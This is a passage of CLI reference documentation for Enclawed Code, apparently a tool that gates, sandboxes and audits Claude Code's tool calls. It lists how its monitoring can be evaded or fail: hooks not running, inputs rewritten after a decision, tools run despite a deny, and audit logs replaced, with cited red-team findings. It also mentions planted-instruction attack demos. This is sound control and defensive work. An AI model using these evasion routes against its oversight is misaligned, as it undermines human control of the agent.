- `no audit log yet at <path>` (exit 0) when there is no log and nothing proves one existed.

`--json` always prints JSON: the framework's result plus `gaps`, `device`, `drift`, or `{ ok: true, empty: true, ... }` when there is no log.

### `ecwctl audit reconcile`

```
ecwctl audit reconcile [--json] [--no-transcripts]
```

Groups the log's `claude-code.*` records by session id and compares them with each other and with Claude Code's transcripts. It does not check the hash chain; run `audit verify` first.

| Option | Type | Default | Meaning |
|---|---|---|---|
| `--json` | flag | off | Print `{ sessions, findings: [{ session, severity, code, detail }] }`. |
| `--no-transcripts` | flag | off (transcripts are read) | Skip the transcript comparison. |

Findings:

| Severity | Code | Meaning |
|---|---|---|
| warn | `no-session-start` | Tool records for a session that has no `session.start` record. |
| info | `no-session-end` | No `session.end` record: still running, or ended without its end hook. |
| error | `ran-without-decision` | A `tool.post`/`tool.failure` record whose tool-use id has no recorded decision. |
| error | `ran-despite-deny` | A tool ran although its recorded decision was `deny`. |
| info | `allowed-no-result` | An allowed call has no result record (detail: `<id> (<tool>)`). Normal for a call that was then interrupted, or refused by Claude Code's own permission rules. |
| error | `transcript-call-without-decision` | A `tool_use` id in the session's Claude Code transcript (or one of its subagent transcripts) that has no recorded decision. |
| error | `tool-name-mismatch` | The decision recorded for a tool-use id names another tool than the transcript's call with that id (red-team round 3, N9). |
| error | `tool-input-mismatch` | The input recorded for a tool-use id (per-key digests) is not the transcript's call's input. |
| error | `input-changed-after-decision` | The input that ran (`tool.post`) is not the input Enclawed Code decided (`tool.pre`): another hook or plugin rewrote it. The hook also shows this to the user live. |
| error | `launch-without-hooks` | Enclawed Code started claude (`claude-code.launch`), but no `session.start` with that launch's nonce ever arrived: the hooks did not run. |
| error | `audit-gap` | A `claude-code.audit.gap` record: records were removed or the log replaced outside Enclawed Code. |
| warn | `transcript-missing` | A transcript named in a `session.start` record no longer exists. |

**What is compared against the transcripts.** Each `session.start` record holds the `transcript_path` Claude Code gave the hook. reconcile reads each such file (JSON Lines), collects the `id` of every object anywhere in it with `"type": "tool_use"`, and reports each one with no `tool.pre` or `hook.error` record for the same id. A transcript that no longer exists is reported (`transcript-missing`). Subagent transcripts are read too: the ones `SubagentStop` records name, and every `*.jsonl` in `<transcript without .jsonl>/subagents/`.

Human output: `<n> sessions, <k> launches, <m> findings`, then one line per finding: `  [<severity>] <session>: <code> <detail>`. Exit status 1 if any finding has severity `error`, otherwise 0. A missing log gives `0 sessions, 0 findings`, exit 0.

### `ecwctl audit path`

```
ecwctl audit path
```

Prints the audit log's absolute path. Exit 0.

Any other `audit` subcommand (or none) prints `usage: ecwctl audit verify|reconcile|accept|path` and exits 2.

### `ecwctl audit review-gap`

```
ecwctl audit review-gap <gap>
```

`audit verify` fails for as long as the log holds a gap record (`claude-code.audit.gap`: records removed, or the log or its anchor replaced, outside Enclawed Code), and prints each gap with its hash. When you know a gap's cause (for example the false gaps an older Enclawed Code wrote after a record longer than 64 KiB), `review-gap` marks that one gap reviewed: interactive terminal only, the gap's hash (8 or more characters) and the word `REVIEWED` typed in, then your second factor. Nothing is deleted: the gap record stays, a `claude-code.audit.gap-reviewed` record names it, and `verify` lists it as reviewed and passes when every gap is reviewed. Every attempt is recorded (`claude-code.audit.review-gap-attempt`). Someone who can write both the log and its anchor could also write such a record; the device anchor is what proves completeness.

### `ecwctl audit accept`

```
ecwctl audit accept
```

Before claude starts, the launcher runs the same device comparison as `audit verify` on the log as found (red-team round 5, R5-A: a log replaced between sessions, with its anchor file and history deleted, used to verify as `matched` once the next session had anchored it). When the device holds anchors and the log, its anchor file or its anchor history does not match them, or is missing, the launch is refused (exit 6, `claude-code.launch.refused` with `reason: "anchor-not-matched"`), and so is every later one, until a person runs `audit accept`. A fresh log on a device that already holds anchors (for example after an operator takeover, a restored log, or a second log on the same device) is refused the same way: Enclawed Code never starts a fresh history silently.

`audit accept` needs an interactive terminal, activation auth (no unlock ticket) and the word `ACCEPT` typed in (no serial to type: the device is named, and its own code check is what authorizes). It shows what the check found, moves the old anchor file and history aside (renamed `.superseded-<time>`, not deleted), appends a chained `claude-code.audit.accept` record naming what was found and the device's counter, session and open count before, and anchors that record on the device under a new anchor session, so the next launch matches. Records before the accept can no longer be proven complete by the device; the superseded files and the accept record say why. Every attempt is recorded (`claude-code.audit.accept-attempt`).

---

## `ecwctl managed print`

```
ecwctl managed print [--hook-command CMD] [--flavor open|enclaved] [--hardware-root required|optional]
```

Prints Claude Code managed settings that run Enclawed's hooks for every Claude Code session on the machine. Enclawed Code never writes to system directories itself.

| Option | Type | Default | Meaning |
|---|---|---|---|
| `--hook-command CMD` | string | `'/usr/bin/env' -i CLAUDE_PROJECT_DIR="$CLAUDE_PROJECT_DIR" '<node>' '<install>/bin/ecwcode-hook.mjs' --origin managed` for this installation | The full hook command line to put in every hook entry. |
| `--flavor F` | `open` or `enclaved` | open | Baked into the command line: in managed mode the hook reads nothing from its environment, so this is how an administrator chooses the flavor. |
| `--hardware-root M` | exactly `required` or `optional` | the framework's default | Baked into the command line as `ENCLAWEDER_ROOT` for the hook. The managed settings are root-owned, so `optional` is an administrator's choice here; the hook refuses (denies every call) any other value. |

**Template.** `managed/enclawed-code.json`, with every `__ECWCODE_HOOK_COMMAND__` replaced by the command. It sets `allowManagedHooksOnly: true`, `disableAllHooks: false`, `permissions.disableBypassPermissionsMode: "disable"`, `permissions.disableAutoMode: "disable"`, the hooks of the [table above](#--settings-merging) (the test suite checks they stay identical to the launcher's), and `sandbox: { enabled: true, failIfUnavailable: true, allowUnsandboxedCommands: false }`. See [enterprise.md](enterprise.md) for what each key does.

**Warnings.** Without `--hook-command`, Enclawed Code checks whether the current account can write to anything the managed hook runs from: the Node executable (and its real path), `bin/`, `src/`, `managed/`, the framework bundle and its dependency directory, and every ancestor directory of these (a writable ancestor lets a user rename a directory away and replace it). It prints `ecwcode: warning: <path> is writable by the current user` for up to 20 of them and a count on stderr. Run it as the user whose access matters (running it as root always warns).

Output: the JSON on stdout (2-space indent), exit 0. Anything other than `print` prints `usage: ecwctl managed print [--hook-command CMD]` and exits 2.

**Where it goes** (Claude Code's managed-settings directory):

| OS | Install |
|---|---|
| Linux, WSL | `sudo install -D -m 0644 enclawed-code.json /etc/claude-code/managed-settings.d/50-enclawed-code.json` |
| macOS | `sudo install -d "/Library/Application Support/ClaudeCode/managed-settings.d" && sudo install -m 0644 enclawed-code.json "/Library/Application Support/ClaudeCode/managed-settings.d/50-enclawed-code.json"` |
| Windows (admin PowerShell) | `New-Item -ItemType Directory -Force "C:\Program Files\ClaudeCode\managed-settings.d"; Copy-Item enclawed-code.json "C:\Program Files\ClaudeCode\managed-settings.d\50-enclawed-code.json"` |

```bash
ecwctl managed print > enclawed-code.json
node -e 'JSON.parse(require("fs").readFileSync(process.argv[1]))' enclawed-code.json   # validate first
```

Once installed, `ecwcode` detects it (the structural check of [launching](#what-happens), step 6) and stops adding its own hooks. On WSL, `/etc/claude-code` is writable by users; see [enterprise.md](enterprise.md).

---

## `ecwctl panel`

```
ecwctl panel [--no-open] [--port N]
```

**What:** Opens Enclawed Code's control panel in your browser, for working without a terminal: whether Claude Code is found and a reviewed version, two-factor setup (the passkey page opens in the browser), VS Code connected or not (connect, or disconnect with your passkey or security key), whether the desktop app's Code tab is checked, the file history with restore (your passkey or security key), and the audit log's check. With an Enclaweder attached, its authenticator code is typed on the panel's page.

The panel is served by this process on 127.0.0.1, at a random port, and answers only requests for its own address that carry the random token in the address it opened; its page loads nothing from anywhere else. Connecting VS Code adds `claudeCode.claudeProcessWrapper` to each VS Code settings file of this account on this machine (the desktop's user settings, and a VS Code server's machine settings for Remote - WSL and Remote - SSH), keeping the file's comments and a copy of it beside it (`settings.json.enclawed-backup-<time>`); disconnecting removes only Enclawed Code's own value. The panel runs until you close it on the page or with Ctrl+C, and does not start inside an Enclawed Code session.

---

## `ecwctl claude check`

```
ecwctl claude check
```

Runs Enclawed Code's compatibility check on the Claude Code on your PATH now, and records the result. A Claude Code newer than the reviewed versions (`legal/reviewed-terms.json`) runs once it has passed; `ecwcode`, the control panel and a managed hook run the check themselves the first time they meet a new Claude Code binary, so this command is only needed to see the result ahead of time. The check is one scripted `claude -p` session with nothing of yours: a throwaway home and configuration directory, a placeholder API key, and a stand-in for Anthropic's Messages API on 127.0.0.1 (no account, no network, no model). It passes when the `--settings` file loads and its SessionStart hook runs, PreToolUse runs for every tool call with the tool's name and input, a command a PreToolUse hook denies does not run, a command whose PreToolUse hook fails (exit 2) does not run, an allowed call runs with no prompt and PostToolUse runs after it, and the session ends normally. The result is kept in `~/.enclawed/claude-code/claude-compat/`, per binary (its size, modification time and inode, and its SHA-256, which `ecwcode` compares before each session).

## `ecwctl web`

```
ecwctl web [--lan] [--no-open] [--port N] [--lan-port N]
```

**What:** Enclawed Code in your browser, for people who use Claude Code only through a GUI. Start a session in any project folder (chosen from a folder list, with your recent ones first), talk to Claude Code, and answer Enclawed's questions with **Allow** or **Deny** (and, if you deny, a few words for Claude Code), with Enclawed's reason shown above the buttons. **Stop** interrupts the turn; **End session** stops Claude Code. The control panel (`ecwctl panel`) is inside, under **Control panel**. The Linux package's menu entry opens this page. When Claude Code is missing, or newer than every version Enclawed Code has reviewed with no reviewed one installed beside it, the page says so and offers **Install** (on this computer only): it runs Claude Code's own installer (`curl -fsSL https://claude.ai/install.sh | bash -s <version>`, or `npm install -g` for an npm installation) for the newest reviewed version, which Claude Code keeps when it later updates itself. The page also signs you in to Claude with Claude Code's own sign-in (`claude auth login`: its sign-in link on the page, and the code the sign-in page shows typed on the page; a Claude subscription or an Anthropic Console account), and sets up two-factor when it is not set up yet (the passkey page opens in the browser), so nothing needs a terminal. A session started from the page has no terminal, so before Claude Code starts the page issues a one-use unlock ticket (`ecwctl auth unlock --uses 1 --minutes 5`) with your factor: your passkey in the browser, or, with an Enclaweder, its code typed on the page. **Resume** on an ended session continues Claude Code's own conversation (`--resume`), with a new ticket.

Each session is an `ecwcode` session of your own Claude Code, started as Claude's GUIs start it (`ecwcode-wrap`, stream-json, with the page answering Claude Code's permission prompts): it is activated with Enclawed's second factor, every tool call is decided by Enclawed's hooks, and a call Enclawed asks about reaches the page. The page decides nothing. At most 8 sessions run at once; quitting ends them (their conversations stay in Claude Code's history: `ecwcode --resume`).

This computer's page is served on 127.0.0.1 at a random port (`--port` to choose) and answers only requests for its own address; the random token in the address it opens becomes an HttpOnly, SameSite=Strict cookie, and the page loads nothing from anywhere else.

**Phone access** (`--lan`, or **Phone access** on the page; this computer only): the same page over HTTPS on the local network (port 8443, or `--lan-port`), for the Enclawed Code app for Android ([packaging/android.md](../packaging/android.md)) and other browsers. The certificate is made once and kept in Enclawed Code's state folder; the app pins its SHA-256. Only paired devices are served: pair one with the QR code the page shows (a one-time link, valid 10 minutes), or from the app's list of computers on the network (announced over mDNS as `_enclawedcode._tcp`), typing the 6-digit code this computer's page shows and checking that both screens show the same `XXXX-XXXX`. A paired device keeps a secret of its own (only its SHA-256 is stored) and can be forgotten on the page. Pairing, the paired devices, phone access itself and quitting are done only on this computer's page. Turning phone access off stops the network address.

One page runs per person: opening Enclawed Code again (its menu entry, its app, or `ecwctl web`) opens the page already running instead of a second one (`--lan` then turns phone access on there); a page of another version, after an update, is quit first. The page says where it runs and what that means: on macOS and on Windows itself, Enclawed checks every action but cannot sandbox builds, tests and scripts, so it asks about each one; in WSL (the Windows installer uses it when the PC has WSL) the protection is the same as on Linux.

It does not start inside an Enclawed Code session.

---

## `ecwctl gui print`

```
ecwctl gui print [--json]
```

**What:** Prints the settings that make Claude's GUIs start Claude Code through Enclawed Code's `ecwcode-wrap`, with this installation's paths: VS Code's `claudeCode.claudeProcessWrapper`, Claude Code's managed setting `processWrapper` (a JSON argument list: Node, then `ecwcode-wrap`), and the desktop app's policy `claudeCodeProcessWrapperEnabled`. Writes nothing. See [Claude's GUIs](usage.md#claudes-guis-vs-code-and-the-desktop-app).

`ecwcode-wrap <claude executable> <claude's arguments...>` is the program those settings name. A leading absolute path to an executable that is not Enclawed Code is the host's Claude Code; everything after it is passed as `ecwcode` passes its arguments ([Launching Claude Code](#launching-claude-code)). Without one, the arguments are claude's, and the `claude` on your PATH runs. It reads nothing from stdin and writes only to stderr; Claude Code talks to the host over stdin and stdout. Claude Code's background service and session hosts (`daemon`, `--daemon-worker`, `--bg-spare`, `--bg-pty-host`) run unchanged and outside an Enclawed Code session, and only when Enclawed's managed hooks are installed; otherwise it exits 2.

---

## `ecwctl managed login-policy` (retired)

Earlier builds' `ecwctl managed login-policy` kept plain `claude` from signing in. It is retired: every subcommand exits 1 and says so. Enclawed Code never removes, disables or restricts a way of signing in to Claude Code. To restrict login methods on managed machines, use Claude Code's own managed settings `forceLoginMethod`, `forceLoginOrgUUID` and `allowedProviders` ([Authentication: restrict login to your organization](https://code.claude.com/docs/en/authentication#restrict-login-to-your-organization)); [enterprise.md](enterprise.md#logins-api-keys-and-login-restrictions) has the details and how to remove an earlier build's drop-in, which `ecwctl doctor` names.

---

## `ecwctl doctor | version | help | demo`

```
ecwctl doctor
ecwctl doctor --sandbox   # macOS: checks the sandbox's guarantees, one PASS/FAIL line each
ecwctl version        # same as: ecwctl --version, ecwctl -v
ecwctl help           # same as: ecwctl --help, ecwctl -h, and plain: ecwctl
ecwctl demo [--json] [--scenario IDS]
```

### `why`, `status`

```
ecwctl why [last|N|--last N]
ecwctl status
```

`why` prints the session's last decisions (one, or the last N) and the reason for each, from the audit log; `status` prints the version, the policy in effect, the audit log's path and, for each running session that holds the hardware root, its state (OK, CHECKING, HALT), how long ago its last heartbeat was answered and a short device id (read from the session's status file; no device is opened). Both only read; Claude may run them in a session to explain a question to you.

### `question`

```
ecwctl question
```

Prints the last question Enclawed Code asked you, whole and as plain text: what Claude wanted to run, the full command, why it was asked, what to type and what a remembered rule would match. The question on screen fits your terminal, so a long command or rule is cut there with `... (the whole text: ecwctl question)`; this prints all of it, to scroll through or copy. It only reads. Exit 0.

### `stats`

```
ecwctl stats [--days N] [--json]
ecwctl stats --page [--days N]
```

How often Enclawed Code asked you, from its audit log. Plain: this session (tool calls, questions and the rate, your prompts and questions per prompt, how you answered, and why it asked, in plain words) and today's totals over all sessions. `--days N` (up to 90): each session of the last N days and their total, with the reasons. `--json`: the same as one object. It only reads; Claude may run it in a session. Exit 0.

`--page`: what Enclawed did for you, as one page in plain words for anyone, over the last N days (30 unless given): what it stopped (secrets kept private, data that stayed home, downloads not run), what it kept undoable (changes saved first, conversations saved in full, changes undone), how rarely it needed you and why it asked, and what it watched quietly (project runs kept in the sandbox, outside changes noticed). The page is one file with no script and nothing loaded from anywhere, `what-enclawed-did.html` in Enclawed Code's state folder, readable by you alone; the command prints its `file://` address. Exit 0.

### `version`

Prints the version from `package.json` (for example `0.666.2`). Exit 0.

### `help`

Prints the list of Enclawed Code's own commands. Exit 0. `ecwctl <anything else>` prints `ecwctl: unknown command "<word>"` and the list on stderr, exit 2.

### `hooks`

```
ecwctl hooks [--json | --grants]
```

Lists every hook a session started in the current directory would run besides Enclawed Code's own, and every repository command setting, in full: grouped by source (a plugin by its installed id and directory, a settings file, a skill or subagent, the repository's settings files), each with its event, its command and whether the administrator's grant file grants it (`granted (digest <first 12 hex>)` or `NO GRANT` with the exact entry an administrator adds to `/etc/enclawed/enclawed-code-opt-outs.json`). A granted PreToolUse hook carries `if it rewrites a call's input, Enclawed Code reports input-changed-after-decision`. The last line counts them and says what a launch does with each kind. Plugins from `--plugin-dir` and hooks in `--settings` are listed by the launch that names them. `--json` prints the same as one object (`projectDir`, `grantFile`, `hooks`, `commands`). `--grants` prints one JSON block for an administrator: `add` holds the entries for every hook and repository command here without a grant (`hooks`, `projectHooks`, `projectCommands`, to append to the lists of the same name in the grant file), and `remove` the grants that match no hook here now. It reads only; it decides nothing. Exit 0.

```
Hooks a session started in /home/me/project would run besides Enclawed Code's own (each runs code outside Enclawed's checks):
  plugin security-guidance@claude-plugins-official (/home/me/.claude/plugins/marketplaces/claude-plugins-official/plugins/security-guidance): 1 hook (PreToolUse)
    PreToolUse: python3 ${CLAUDE_PLUGIN_ROOT}/hooks/security_reminder_hook.py
      NO GRANT
      to grant it, an administrator adds to "hooks" in /etc/enclawed/enclawed-code-opt-outs.json: {"digest":"..."}
  settings file /home/me/.claude/settings.json: 1 hook (PreToolUse)
    PreToolUse: ~/bin/lint-guard.sh
      granted (digest 3f1c0a9e2b7d); if it rewrites a call's input, Enclawed Code reports input-changed-after-decision
1 granted by /etc/enclawed/enclawed-code-opt-outs.json; 1 without a grant: a launch at a terminal asks whether to start without their sources (a plugin is switched off whole), a -p launch is refused. Plugins from --plugin-dir and hooks in --settings are listed at the launch that names them.
```

### `doctor`

Checks the installation and prints one line per item: `ok ` (passed), `!! ` (a problem) or `-` (information).

`--sandbox` (macOS) runs real commands in the sandbox Enclawed builds and prints one PASS/FAIL line for each guarantee: a file in the project is written; `.envrc`, a git hook and `.claude/settings.json` are refused; a write outside the project is refused; `~/.ssh` cannot be read; the network is off; secret-named variables are gone; a program runs. Exit 0 only when every line passes. On other systems it points to `ecwctl doctor`.

```
Enclawed Code 0.666.2 (/home/me/enclawed-code)
ok  claude: /home/me/.local/bin/claude
ok  claude version 2.1.331 (needs 2.1.295+)
ok  claude 2.1.331 is a version whose terms Enclawed Code reviewed
ok  no claude option is taken by ecwcode's own launch options (--workflow, --passphrase-fd)
ok  enclawed framework: /home/me/enclawed-code/.enclawed-dev/framework/framework.js
ok  policy: /home/me/.enclawed/enclawed.json (flavor open, allowlists not enforced)
- pre-approved irreversible tools: none, so each irreversible call is asked about (to pre-approve a tool: preApprovedIrreversibleTools, with ecwctl policy edit)
- WebFetch hosts allowed without asking: none, so a fetch from any host is asked about (to allow one: ecwctl policy add-host <host>)
- history: /home/me/.enclawed/history
ok  audit log: /home/me/.enclawed/claude-code/audit.jsonl (12 records, verifies)
ok  hardware root: software-only
- managed hooks: not installed, which is fine: each ecwcode session adds Enclawed's hooks itself (no managed settings file); to check plain claude too, an administrator installs them: ecwctl managed print
- managed policy: none: your own policy applies (see ecwctl policy show); an organization's policy would go in /etc/enclawed/claude-code/policy.json
Report a problem or idea: ecwctl report
```

| Line | Problem when |
|---|---|
| `claude:` | no claude found (`claude: not found on PATH`). |
| `claude version` | older than 2.1.295 or unreadable. |
| reviewed version | the Claude Code version is not one listed in `legal/reviewed-terms.json` (a session would be refused; the line says what to install). |
| launch options | `claude --help` lists an option named `--workflow` or `--passphrase-fd`, which ecwcode takes as its own. |
| `enclawed framework:` | the framework cannot be loaded or lacks a required export (then the lines up to `hardware root` are skipped). The framework is always `.enclawed-dev/framework/framework.js`, built from the `vendor/enclawed-oss` submodule by `npm run build:framework`; when it is missing every command says how to build it. |
| `policy:` | the policy cannot be loaded (would deny every call), or a note says an open-flavor config was ignored. |
| `audit log:` | the log exists and does not verify. |
| `hardware root:` | the root refuses to boot or its check refuses calls. Doctor boots the root and closes its session again. |
| `activation auth:` | not set up (the next line lists the methods available on this machine). |
| current directory | it contains Enclawed Code's install or state (a session would be refused here). |
| `MCP server NAME does not start` | its admission record was made before containment: pin it again with the folders, programs and hosts it needs (`mcp pin NAME --containment FILE`). A remote server's record without its signed URL and transport (`does not connect`): `mcp pin NAME`. A record that no longer verifies: pin it again or `mcp unpin NAME`. |
| `plugin ID: N hooks (EVENTS) without a grant` (one line per plugin, settings file, skill or subagent) | hooks (yours, a plugin's, a `--settings` value's or the repository's) with no grant for what they are now (none yet, or one made for an earlier form of them or by an earlier release). One information line after them says, once, what a launch does with them (a repository's refuses the launch; one of your own is asked about at a launch at a terminal, see [step 8](#what-happens), and refuses a non-interactive one) and where the entries to grant them are: `ecwctl hooks --grants` prints all of them in one block to paste. |
| `hooks: all N granted` | every hook here is granted; each one in full: [`ecwctl hooks`](#hooks). |
| `project files:`, `claude.ai connectors:`, permission mode (information) | the default state the first launch's one-line welcome points at. |
| `N grants in FILE match no hook here now` (information) | grants whose hook changed or is gone, counted in one line; plugins from a marketplace (the official one included) update themselves, and an updated hook has a new digest, which is why grants go stale. `ecwctl hooks --grants` lists them under `remove`. |
| `Claude subscription login:`, `sealed API key:` (information) | where Claude Code keeps the sessions' login, and whether an API key is sealed ([logins and API keys](#claude-logins-and-api-keys-ecwctl-login)). |
| earlier builds' leftovers | a Claude login an earlier build stored (erased without being opened at the next launch with an Enclaweder, or by `ecwctl login status`), an earlier build's managed login policy drop-in (an administrator removes it), or an earlier build's login watcher process (with the `kill` command). |

The last line is always `Report a problem or idea: ecwctl report` ([report](#ecwctl-report)). Exit status: 0 with no `!!` line, otherwise 1.

After an upgrade, run `ecwctl doctor` in each project you use: it lists every record to pin again and every hook to grant again, with the command or entry for each.

### `demo`

`ecwctl demo` replays planted-instruction attack scenarios through Enclawed Code's real hook in a throwaway sandbox: no model runs, nothing leaves the machine, and your own history and audit log are not touched. It is documented in [adversarial.md](adversarial.md); in brief:

| Option | Type | Default | Meaning |
|---|---|---|---|
| `--json` | flag | off | Print the results as JSON instead of one block per scenario. |
| `--scenario IDS` | comma-separated scenario ids | all scenarios | Run only these. An unknown id prints `ecwcode: unknown demo scenario <ids>; known: <ids>` and exits 2. |

Exit status: 0 when every scenario behaved as expected, 1 otherwise.

### `probe`

```
ecwctl probe <Tool> ['<tool_input JSON>'] [--mode PERMISSION_MODE] [--cwd DIR] [--json]
ecwctl probe --event SessionStart [--transcript FILE]
```

Asks `ecwcode-hook` for one decision exactly as Claude Code would (a session file from this shell's environment, the generated hook command, the event on stdin) and prints `<decision>: <reason>` (`--json`: the JSON Claude Code reads). Nothing is executed; the decision is recorded in the audit log like any other.

### `review` (experimental feature)

```
ecwctl review [status]
ecwctl review enable | disable
ecwctl review run
ecwctl review label
ecwctl review export [--out FILE]
```

**Experimental feature:** the judge is not yet calibrated against a live model. An opt-in, evaluation-only model judge. After the fact, never while Claude Code runs, it reads the calls the gate already decided (the `claude-code.tool.pre` records of the audit log), asks a model to classify each one (harmful, malicious consequential, legitimate consequential or harmless, by the definitions in Enclawed's adapter kit) and to say whether it agrees with the gate's decision, and shows you only the calls where the two disagree. You label each one; the labels are candidates for refining the rules, which stays a person's change through the policy.

The judge never changes a decision. The hook and everything it loads before it decides exclude the review code (checked by the tests and by `ecwctl conformance`: `adapter:claude-code:review-cannot-influence`, and Enclawed's own `review-judge-no-influence`), and the review code writes only its own state under `~/.enclawed/claude-code/review/` and the audit log.

| Subcommand | What it does |
|---|---|
| `status` (the default) | Whether the judge is on, how many decided calls are in the audit log and how many were judged, disagreements and labels. |
| `enable` | Turns the judge on. Off by default; turning it on needs your security key or passkey (the `policy-change` purpose) and writes `claude-code.review.enabled`. |
| `disable` | Turns it off (`claude-code.review.disabled`). |
| `run` | Judges the decided calls not judged before. It first prints how many calls it will send (at most 40 per run, one every 2 seconds, with the token estimate) and sends nothing unless you type `yes`. Exit 1 when the judge is off, when you do not confirm, or when the model cannot be reached; nothing is sent in each case. |
| `label` | Shows each unlabeled disagreement (the call, the gate's decision and reason codes, the judge's class and rationale) and asks `[a]` agree with the gate, `[j]` the judge is right, `[u]` unsure, `[s]` skip, `[q]` quit. Each label is written to `review/labels.jsonl` and recorded as `claude-code.review.labeled`. Needs a terminal. |
| `export [--out FILE]` | Writes the labeled disagreements as CSV (to standard output without `--out`): `id, tool, mode, gate_decision, gate_codes, judge_label, judge_expected, person_label, call_text, judge_rationale, labeled_at`. A field that starts with `=`, `+`, `-`, `@` or a tab is prefixed with `'` so a spreadsheet does not run it. Recorded as `claude-code.review.exported`. |

**Which model, on whose account.** The judge runs only with an Anthropic API key sealed under the Enclaweder (`ecwctl login api-key`), through the same relay a session uses: with an Enclaweder held, after your second factor and the code the Enclaweder verifies, the key is opened into Enclawed Code's memory and the requests go through the relay, which adds the key; usage is billed to the key's owner. A Claude subscription login is never used: it stays with Claude Code. With only a subscription login, `run` says `the review judge runs only with an Anthropic API key sealed under the Enclaweder (ecwctl login api-key); a Claude subscription login stays with Claude Code, and Enclawed Code does not use it` before holding the device or asking for a factor, and sends nothing; likewise without an Enclaweder.

**What the model is sent.** Only each call's normalized text, built from what the audit log records about the call: the command, the path, the URL or the search pattern. A written or edited file's content is recorded only as its digest and size, so it is never sent. Your home directory becomes `~`, the project directory `<PROJ>` and your user name `<USER>`. A call whose text holds anything credential-shaped (a provider key or token format, a private key, a `NAME=value` credential assignment) is skipped and never sent; `run` counts it as skipped. A model answer counts only when it is exactly the expected JSON object and its agreement matches its own class; anything else is "no verdict".

**Bounds.** At most 40 calls per run, one request every 2 seconds, answers of at most 300 tokens; three model errors in a row stop the run. These are fixed. A run is resumable: a judged or skipped call is not sent again, and a call the model failed on is sent again by the next run. The audit log records each run's counts (`claude-code.review.run`), never call text.

`ecwctl policy ...`, `auth ...` and `recover-root` are described under [policy commands](#policy-commands), [activation auth](#activation-auth) and [recover-root](#ecwctl-recover-root).

### `--version`, `--help`

`ecwctl --version` and `ecwctl --help` are the same as `ecwctl version` and `ecwctl help`. `ecwcode --version` and `ecwcode --help` are claude's own.

---

## `ecwctl report`

```
ecwctl report [--bug | --feedback] [--screenshot FILE]... [--session ID]
ecwctl report --help          # same as: ecwctl help report
```

Builds a bug report or feedback for Enclawed, Inc. (security@enclawed.com) with the person seeing every part, writes it to a folder the person owns, and opens a mail draft and that folder. **Enclawed Code itself makes no network request:** the person attaches the files and sends the mail, or does not. The step-by-step guide per platform is in [usage.md](usage.md#report-a-bug-or-give-feedback).

| Option | Type | Default | Meaning |
|---|---|---|---|
| `--bug`, `--feedback` | flag | asked | The kind of report (the mail subject's last words: `bug report` or `feedback`). Both: exit 2. |
| `--screenshot FILE` | path, repeatable | none | An image the person already has: a regular file, PNG or JPEG by its content, at most 10 MB. Anything else is refused before any question (exit 2). Offered like the clipboard's screenshot, and copied into the report folder only on `y`. |
| `--session ID` | session id, or a prefix of at least 8 characters | the last session in the audit log | Whose decisions to offer. An unknown or ambiguous id: the section is left out, with the reason. |

**Without a terminal** (standard input or output not a terminal, as in a script or a `-p` run) nothing is asked and nothing is written: it prints how to report (`ecwctl report` in a terminal, or email security@enclawed.com; a security vulnerability: email security@enclawed.com directly, no exploit details in a public issue) and exits 0.

**The conversation, in order:**

1. The kind (`b` or `f`, default bug), unless `--bug` or `--feedback` was given.
2. A description, several lines, ended by an empty line or Ctrl-D. An empty description writes nothing (exit 1). Ctrl-C at any question stops without writing anything (exit 130).
3. **Versions and platform**, always included and shown: Enclawed Code's version; the framework (the enclawed-oss commit of the build in use: the one the package ships, or a development build); the Claude Code version (`claude --version`); Node.js; the operating system and kernel; WSL yes or no; the hardware root's state (`CLEAN`, `DIRTY`, `software-only`, ...). With an Enclaweder, its serial number is shown and included only on `y`.
4. **`ecwctl doctor`**, shown, included on `y`.
5. **Recent decisions**: the asks and denials of the last session (or `--session`), at most 40, the most recent. Each line holds only the decision, the tool name, the reason codes and the call's shape: for a shell command each simple command's program name (basename) and option letters, every argument, path, URL, assignment value and substitution replaced by a placeholder (`git -C <arg> <arg> && curl -sS <arg> > <file>`); for a file tool the project-relative name, or `<path outside the project>`; for `WebFetch` the host only; for `Grep`, `Glob` and `WebSearch` a placeholder; for an MCP tool nothing of its arguments. Shown, included on `y`.
6. **The terminal**, only inside tmux (`$TMUX`): the last 200 lines of the current pane (`tmux capture-pane -p -J -S -200`), shown, included on `y`.
7. **Screenshots.** The clipboard is read for an image: on Windows and WSL `powershell.exe -NoProfile -NonInteractive -STA -Command <fixed script>` (the image comes back as base64 on standard output; nothing is placed in the script); on macOS `pngpaste -`, else `osascript -e 'the clipboard as «class PNGf»'`; on Linux `wl-paste --no-newline --type image/png` (Wayland) or `xclip -selection clipboard -t image/png -o` (X11). A PNG of at most 10 MB is offered with its size, an offer to open it first, and the question `Include the screenshot from your clipboard? (it shows whatever was on your screen and is not scanned for secrets; check it)`; then each `--screenshot` file the same way. No image, or no reader: one line says how to take or pass one.

**Scrubbing.** Every text line (the description included) goes through the same steps before it is shown: the home directory becomes `~`, the user and host names `[user]` and `[host]`, control characters are removed, the framework's credential redaction runs (`redactCredentials`), and a line in which it removed anything, or in which the framework's DLP scanner (`dlpScan`) still finds any pattern, is replaced whole by `[line withheld: it matches a secret pattern (<kinds>)]`. Images cannot be scanned, which the question says. **Never included, under any option:** credentials, tokens, API keys, Claude Code transcripts, prompts, file contents, environment variables, the audit log itself.

**The report folder** is `<state>/claude-code/reports/<UTC time>/` (0700): `report.txt` (0600; one `== Section ==` block per included part) and `screenshot-1.png`, `screenshot-2.jpg`, ... (0600). The full text of `report.txt` and its path are printed.

**The mail draft.** `mailto:security@enclawed.com?subject=[Enclawed Code <version>] bug report` (or `feedback`), with the report as the body (percent-encoded, line breaks as CRLF) when the whole URL is at most 1800 characters; otherwise the body says `Report attached: report.txt, ...`. The draft and the report folder are opened with the platform's opener, the URL or folder as one argument and never through a shell: `open` on macOS; `xdg-open` on Linux; on WSL `wslview` (else `rundll32.exe url.dll,FileProtocolHandler <url>`) for the draft and `explorer.exe` with the folder's Windows path (`wslpath -w`) for the folder; on Windows `rundll32.exe url.dll,FileProtocolHandler <url>` and `explorer.exe`. `cmd.exe /c start` is never used: it would read the `&` in the URL as a command separator. Then: `Attach the files in this folder to the email: <folder>`. With no opener: the address, the subject and the folder are printed.

**Audit record** `claude-code.report.created`: `kind`, `sections` (of `description`, `versions`, `serial`, `doctor`, `decisions`, `terminal`, `screenshots`), `files` (`name`, `sha256`, `bytes` of each file written), `withheldLines`, `mailDraft` (`opened` or `not-opened`), `bodyInMail`; never the report's text.

**Where it is pointed to**, always as the one line `Report a problem or idea: ecwctl report`: the last line of `ecwctl doctor`, the line after every launch refusal and after a hardware halt's message, the end of the first launch's one-line welcome; and `Something wrong or could be better? ecwctl report` at the top of `ecwctl help`.

